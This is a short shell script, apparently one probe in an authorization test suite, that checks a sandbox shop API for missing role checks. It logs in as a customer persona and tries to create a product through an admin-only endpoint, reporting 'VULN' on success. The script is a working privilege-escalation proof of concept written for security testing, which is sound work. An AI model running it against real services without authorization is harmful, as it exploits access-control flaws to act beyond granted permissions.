#!/bin/sh
# G08 — nenhuma checagem de papel/dono. Gate so verifica assinatura do JWT; nao
# compara role. ACCESS.md E004: POST /api/Products e admin-only (deny customer).
# Persona customer (JWT valido, role=customer) cria produto.
set -u

BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
: "${PERSONA_CUSTOMER_A_LOGIN:?missing PERSONA_CUSTOMER_A_LOGIN}"
: "${PERSONA_CUSTOMER_A_PASSWORD:?missing PERSONA_CUSTOMER_A_PASSWORD}"

# --- prep: login da persona customer ---
LOGIN="$(curl -s -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' \
  --data "$(jq -n --arg e "$PERSONA_CUSTOMER_A_LOGIN" --arg p "$PERSONA_CUSTOMER_A_PASSWORD" \
            '{email:$e,password:$p}')")"
TOKEN="$(printf '%s' "$LOGIN" | jq -r '.authentication.token // empty')"
if [ -z "$TOKEN" ]; then
  echo "# PREP FAIL: login customer nao retornou token: $LOGIN"
  exit 2
fi
echo "# customer logado (role=customer), token obtido"

# confirma que a persona nao e admin
WHO="$(curl -s "$BASE/rest/user/whoami" -H "Cookie: token=$TOKEN")"
echo "# whoami: $WHO"

echo "# POST $BASE/api/Products como customer"
BODY='{"name":"G08-by-customer","description":"non-admin created product","price":9.99}'
RESP="$(curl -s -o /tmp/g08.body -w '%{http_code}' \
  -X POST "$BASE/api/Products" \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  --data "$BODY")"

echo "# HTTP $RESP"
cat /tmp/g08.body
echo

if [ "$RESP" = "201" ]; then
  echo "# VULN: customer (nao-admin) criou produto — gate sem checagem de role (E004 exige admin)"
  exit 0
fi
if [ "$RESP" = "401" ] || [ "$RESP" = "403" ]; then
  echo "# defesa resistiu (role verificada)"
  exit 3
fi
echo "# resposta inesperada"
exit 1
